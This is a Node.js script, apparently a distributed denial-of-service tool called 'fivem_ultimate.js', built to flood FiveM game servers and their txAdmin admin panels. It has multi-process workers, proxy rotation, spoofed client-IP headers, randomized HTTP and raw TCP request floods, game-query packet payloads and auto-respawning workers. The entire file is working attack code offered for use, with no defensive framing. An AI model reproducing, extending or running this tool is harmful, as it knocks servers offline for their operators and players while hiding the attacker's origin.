const fs = require('fs');
const cluster = require('cluster');
const net = require('net');
const url = require('url');
const http = require('http');
const https = require('https');

const ignoreErrors = [
    'ECONNRESET', 'ECONNREFUSED', 'ETIMEDOUT', 'ESOCKETTIMEDOUT',
    'EPIPE', 'EPROTO', 'EAI_AGAIN', 'EHOSTUNREACH', 'ENETUNREACH'
];

process.on('uncaughtException', (e) => {
    if (e.code && ignoreErrors.includes(e.code)) return;
}).on('unhandledRejection', () => {}).setMaxListeners(0);

const args = process.argv.slice(2);
if (args.length < 5) {
    console.log(`Usage: node fivem_ultimate.js <url> <time> <threads> <proxylist> <mode>`);
    console.log(`Modes: HTTP, TCP, MIX, FIVEM, TXADMIN`);
    process.exit(1);
}

const TARGET_URL = args[0];
const ATTACK_TIME = parseInt(args[1]) * 1000;
const THREADS = parseInt(args[2]);
const PROXY_FILE = args[3];
const MODE = args[4].toUpperCase();

let proxies = [];
try {
    const proxyData = fs.readFileSync(PROXY_FILE, 'utf-8');
    proxies = proxyData.split('\n')
        .map(l => l.trim())
        .filter(l => l && !l.startsWith('#'))
        .map(proxy => {
            let parts = proxy.split(':');
            if (parts.length === 2) return { host: parts[0], port: parseInt(parts[1]) };
            if (parts.length === 4) return { host: parts[2], port: parseInt(parts[3]) };
            return null;
        })
        .filter(p => p && p.port > 0 && p.port < 65536);
} catch(e) {}

const targetParsed = url.parse(TARGET_URL);
const targetHost = targetParsed.hostname;
let targetPort = targetParsed.port || (targetParsed.protocol === 'https:' ? 443 : 80);
const isHttps = targetParsed.protocol === 'https:';

const GAME_PORT = 30120;
const TXADMIN_PORT = 40120;

const USER_AGENTS = [
    "CitizenFX/1",
    "CitizenFX/Five",
    "citizenfx/fivem FxDK",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36"
];

const ACCEPT_HEADERS = [
    'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
    'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8',
    'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'
];

const LANGUAGE_HEADERS = [
    'en-US,en;q=0.9',
    'fr-FR,fr;q=0.9,en;q=0.8',
    'de-DE,de;q=0.9,en;q=0.8',
    'ru-RU,ru;q=0.9,en;q=0.8'
];

const ENCODING_HEADERS = [
    'gzip, deflate, br',
    'gzip, deflate',
    '*'
];

const CACHE_CONTROL = [
    'no-cache',
    'no-store',
    'max-age=0',
    'must-revalidate'
];

const CONNECTION_HEADERS = [
    'keep-alive',
    'close'
];

const GAME_PATHS = [
    '/',
    '/info.json',
    '/players.json',
    '/client',
    '/dynamic.json',
    '/status',
    '/ping'
];

const TXADMIN_PATHS = [
    '/login',
    '/',
    '/console',
    '/webadmin',
    '/monitor',
    '/txAdmin/info',
    '/api/status',
    '/api/players'
];

const HTTP_METHODS = ['GET', 'POST', 'HEAD', 'OPTIONS'];

function rand(arr) { return arr[Math.floor(Math.random() * arr.length)]; }

function getRandomProxy() {
    if (!proxies.length) return null;
    return proxies[Math.floor(Math.random() * proxies.length)];
}

function buildHeaders(proxyHost = null, isTxAdmin = false) {
    const headers = {
        'Host': targetHost,
        'User-Agent': rand(USER_AGENTS),
        'Accept': rand(ACCEPT_HEADERS),
        'Accept-Language': rand(LANGUAGE_HEADERS),
        'Accept-Encoding': rand(ENCODING_HEADERS),
        'Cache-Control': rand(CACHE_CONTROL),
        'Connection': rand(CONNECTION_HEADERS),
        'Upgrade-Insecure-Requests': '1'
    };
    
    if (isTxAdmin) {
        headers['cookie'] = 'txAdmin-theme=dark';
    }
    
    if (proxyHost) {
        headers['X-Forwarded-For'] = proxyHost;
        headers['X-Real-IP'] = proxyHost;
        headers['Client-IP'] = proxyHost;
    }
    
    return headers;
}

class AttackWorker {
    constructor() {
        this.running = true;
        this.endTime = Date.now() + ATTACK_TIME;
    }

    async httpFlood(port, paths, isTxAdmin = false) {
        const agent = new http.Agent({ keepAlive: true, maxSockets: 100 });
        
        while (Date.now() < this.endTime && this.running) {
            const proxy = getRandomProxy();
            const path = rand(paths);
            const method = rand(HTTP_METHODS);
            const headers = buildHeaders(proxy ? proxy.host : null, isTxAdmin);
            
            const options = {
                hostname: proxy ? proxy.host : targetHost,
                port: proxy ? proxy.port : port,
                path: proxy ? `${targetParsed.protocol}//${targetHost}:${port}${path}` : path,
                method: method,
                headers: headers,
                agent: agent,
                timeout: 3000,
                rejectUnauthorized: false
            };
            
            const req = (targetParsed.protocol === 'https:' ? https : http).request(options, (res) => {
                res.on('data', () => {});
                res.on('error', () => {});
            });
            
            req.on('error', () => {});
            req.end();
            
            await new Promise(r => setTimeout(r, Math.random() * 5));
        }
    }

    async tcpFlood(port, paths, isTxAdmin = false) {
        while (Date.now() < this.endTime && this.running) {
            const proxy = getRandomProxy();
            const path = rand(paths);
            const headers = buildHeaders(proxy ? proxy.host : null, isTxAdmin);
            
            let request = `${rand(HTTP_METHODS)} ${path} HTTP/1.1\r\n`;
            request += `Host: ${targetHost}\r\n`;
            for (let [k, v] of Object.entries(headers)) {
                request += `${k}: ${v}\r\n`;
            }
            request += `\r\n`;
            
            if (proxy) {
                const socket = new net.Socket();
                socket.connect(proxy.port, proxy.host, () => {
                    socket.write(`CONNECT ${targetHost}:${port} HTTP/1.1\r\n\r\n`);
                    setTimeout(() => {
                        socket.write(request);
                        setTimeout(() => socket.destroy(), 1000);
                    }, 100);
                });
                socket.on('error', () => {});
            } else {
                const socket = new net.Socket();
                socket.connect(port, targetHost, () => {
                    socket.write(request);
                    setTimeout(() => socket.destroy(), 1000);
                });
                socket.on('error', () => {});
            }
            
            await new Promise(r => setTimeout(r, Math.random() * 5));
        }
    }

    async fivemFlood() {
        const payloads = [
            Buffer.from('\xff\xff\xff\xffgetinfo\x00'),
            Buffer.from('\xff\xff\xff\xffgetstatus\x00'),
            Buffer.from('\xff\xff\xff\xffgetrules\x00'),
            Buffer.from('\xff\xff\xff\xffTSource Engine Query\x00'),
            Buffer.from(`GET /info.json HTTP/1.1\r\nHost: ${targetHost}\r\nUser-Agent: CitizenFX/1\r\n\r\n`)
        ];
        
        while (Date.now() < this.endTime && this.running) {
            const proxy = getRandomProxy();
            const payload = rand(payloads);
            const port = GAME_PORT;
            
            if (proxy) {
                const socket = new net.Socket();
                socket.connect(proxy.port, proxy.host, () => {
                    socket.write(`CONNECT ${targetHost}:${port} HTTP/1.1\r\n\r\n`);
                    setTimeout(() => {
                        socket.write(payload);
                        setTimeout(() => socket.destroy(), 500);
                    }, 100);
                });
                socket.on('error', () => {});
            } else {
                const socket = new net.Socket();
                socket.connect(port, targetHost, () => {
                    socket.write(payload);
                    setTimeout(() => socket.destroy(), 500);
                });
                socket.on('error', () => {});
            }
            await new Promise(r => setTimeout(r, Math.random() * 2));
        }
    }

    attackGame() {
        if (MODE === 'TCP') {
            return this.tcpFlood(GAME_PORT, GAME_PATHS, false);
        } else if (MODE === 'FIVEM') {
            return this.fivemFlood();
        } else {
            return this.httpFlood(GAME_PORT, GAME_PATHS, false);
        }
    }

    attackTxAdmin() {
        if (MODE === 'TCP') {
            return this.tcpFlood(TXADMIN_PORT, TXADMIN_PATHS, true);
        } else {
            return this.httpFlood(TXADMIN_PORT, TXADMIN_PATHS, true);
        }
    }

    start() {
        if (MODE === 'TXADMIN') {
            this.attackTxAdmin();
        } else {
            this.attackGame();
        }
    }
}

if (cluster.isMaster) {
    console.log(`Attack sent`);
    
    setTimeout(() => {
        process.exit(0);
    }, ATTACK_TIME);
    
    for (let i = 0; i < THREADS; i++) {
        cluster.fork();
    }
    
    cluster.on('exit', () => { cluster.fork(); });
    
} else {
    const worker = new AttackWorker();
    worker.start();
}